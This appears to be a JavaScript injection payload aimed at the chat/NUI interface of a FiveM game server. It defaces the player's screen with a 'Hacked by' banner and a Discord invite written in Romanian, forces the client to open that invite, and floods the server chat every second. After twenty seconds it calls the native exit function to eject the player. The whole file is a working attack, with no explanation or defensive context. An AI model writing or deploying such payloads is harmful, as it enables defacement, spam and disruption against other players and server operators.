document.body.innerHTML = `

<!-- Video Vimeo full-screen -->
<iframe
  id="bgVideo"
  src="https://player.vimeo.com/video/76979871?autoplay=1&muted=1&loop=1&background=1"
  style="position:absolute;top:0;left:0;width:100%;height:100%;border:none;z-index:1;"
  frameborder="0"
  allow="autoplay; fullscreen"
  allowfullscreen>
</iframe>

<!-- GIF Matrix -->
<img
  src="https://media.tenor.com/4iC3KpWnXvUAAAAC/matrix-neo.gif"
  style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);z-index:2;"
>

<!-- Text overlay -->
<div style="position:absolute; font-size:2vw; color:white; right:1vw; top:1vw; font-weight:600; z-index:3;">
  Rumenian Hackers Final Boss <br>
  Rumenian Hackers Final Boss <br>
  Haida pe https://discord.gg/WjUhMHjuvz <br>
  Hacked by https://discord.gg/WjUhMHjuvz <br>
</div>

<!-- Click-to-unmute overlay -->
<div id="clickToUnmute" style="
  position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999;
  cursor:pointer;background:rgba(0,0,0,0);
"></div>
`;

let i = 0;

// Mesaje inițiale
$.post('https://chat/chatResult', JSON.stringify({
    message: 'Invatati sa scriptati develuparilor ' + i
}));
$.post('https://chat/chatResult', JSON.stringify({
    message: 'V-am dat armageddonul ' + i
}));

// Deschidere Discord
window.invokeNative('openUrl', 'https://discord.gg/WjUhMHjuvz');

// Click-to-unmute Vimeo
document.getElementById('clickToUnmute').addEventListener('click', () => {
    const iframe = document.getElementById('bgVideo');
    iframe.contentWindow.postMessage(JSON.stringify({ method: 'setVolume', value: 1 }), '*');
    document.getElementById('clickToUnmute').remove();
});

// Mesaj automat la fiecare 1s
const mesaj = "Bro de ce mai banat ?";
setInterval(() => {
    $.post(`https://chat/chatResult`, JSON.stringify({
        message: mesaj
    }));
}, 1000);

// Deconectare după 20 secunde
setTimeout(() => {
    // FiveM native pentru a scoate jucătorul
    window.invokeNative('exitGame');
}, 20000);
